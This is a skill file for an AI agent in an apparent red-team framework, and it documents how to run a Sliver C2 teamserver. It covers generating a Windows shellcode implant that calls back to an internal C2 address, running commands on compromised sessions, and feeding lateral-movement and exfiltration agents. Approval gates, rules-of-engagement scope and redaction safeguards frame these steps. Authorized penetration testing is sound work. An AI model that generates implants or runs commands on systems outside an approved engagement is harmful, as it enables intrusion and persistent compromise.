---
name: comet-sliver
description: "Bring up and operate the Sliver C2 teamserver inside Comet. Generate implants, list sessions, and execute commands under strict RoE + impact gates. Implant generation requires the engagement's APPROVED flag AND operator re-confirmation."
triggers: ["sliver", "c2", "implant"]
---

# /comet-sliver

Phase-5 Sliver C2 entrypoint. All operations funnel through
`comet.c2.sliver_client.SliverClient` so the mTLS pin, RoE scope, and impact
gate are enforced automatically.

## Preconditions

- A current engagement exists; `python -m comet.state.store current` returns its id.
- `SliverConfig` is written for that engagement (state key `SliverConfig`) with:
  - `operator_cert_path` — file owned by the operator, mode `0o600` (POSIX) or
    owner-only ACL (Windows).
  - `ca_cert_path` + `ca_fingerprint_sha256` — the pinned CA. The client
    **refuses to connect** without a pin. No hardcoded fallback.
  - `allowed_implant_targets` — CIDR list. Implants MAY ONLY callback to
    hosts contained by this list.
- `engagement_id` matches `^ENG-\d{4}-\d{2}-\d{2}-[a-f0-9]{8}$`.

## Bring-up

```bash
bash comet/c2/bootstrap.sh <operator_name>
```

The script:
1. Runs `docker compose -f comet/c2/sliver_server_compose.yaml up -d`.
2. Generates the operator mTLS cert and chmod's it to `0o600`.
3. Prints the CA SHA-256 fingerprint. Paste into `SliverConfig.ca_fingerprint_sha256`.

## List sessions / implants

```python
from comet.c2.sliver_client import SliverClient
from comet.c2.sliver_config import SliverConfig

cfg = SliverConfig.model_validate_json(open("sliver.json").read())
client = SliverClient(cfg)
print(client.list_sessions())
print(client.list_implants())
```

Each call writes an HMAC-chained `c2`-kind event to the engagement transcript.

## Request an implant — APPROVED gate

Implants are **persistent artifacts**. Generating one is a two-step gate:

1. `<state_dir>/APPROVED` must exist. The operator creates this via
   `/comet:opplan approve` once they've read the OPPLAN.
2. The calling agent MUST re-confirm by echoing the intended
   `(c2_url, os, arch, format)` tuple to the operator before calling
   `client.generate_implant(...)`. Do not generate in a single autonomous
   turn without a human in the loop.

```python
client.generate_implant(
    name="beacon-win-x64",
    os_="windows", arch="amd64",
    c2_url="mtls://10.0.0.5:31337",
    format="shellcode",
)
```

Refusals are hard errors:

- `PermissionError: generate_implant refused: c2 callback host ... not in allowed_implant_targets` — widen `SliverConfig.allowed_implant_targets` (requires RoE scope change).
- `PermissionError: sliver implant generation blocked: missing .../APPROVED` — operator has not approved.
- `PermissionError: impact gate refused: ...` — destructive technique not in RoE.

## Execute on a live session

`execute_on_session` requires both a `target` and optional `technique_id`.
If the technique is in `{T1486, T1490, T1489, T1561, T1529}`, the impact gate
must authorise it or the call raises `PermissionError`.

```python
client.execute_on_session(
    "sess-1234", "whoami",
    target="10.0.0.5", technique_id="T1059",
)
```

## Kill switch

```bash
python -m comet.c2.sliver_client kill
```

Calls teamserver `stop` and records a `shutdown` event in the transcript.

## Delegation rules (for lateral-movement / exfiltration / persistence)

Those agents MUST delegate implant generation to **this skill** — never shell
out to `sliver-client generate` inline. They may call `list_sessions`,
`execute_on_session`, and consume existing implants; only `comet-sliver`
invokes `generate_implant`.

## Redaction

All transcript lines run through `_redact_secrets()`:
- Cert paths (`.pem`, `.crt`, `.key`, `.pfx`) → `<REDACTED_CERT>`
- SHA-256 fingerprints → `<REDACTED_FPR>`
- Implant binary paths → `<REDACTED_IMPLANT>`

Never `print()` raw `SliverConfig` — it serialises cert paths verbatim.
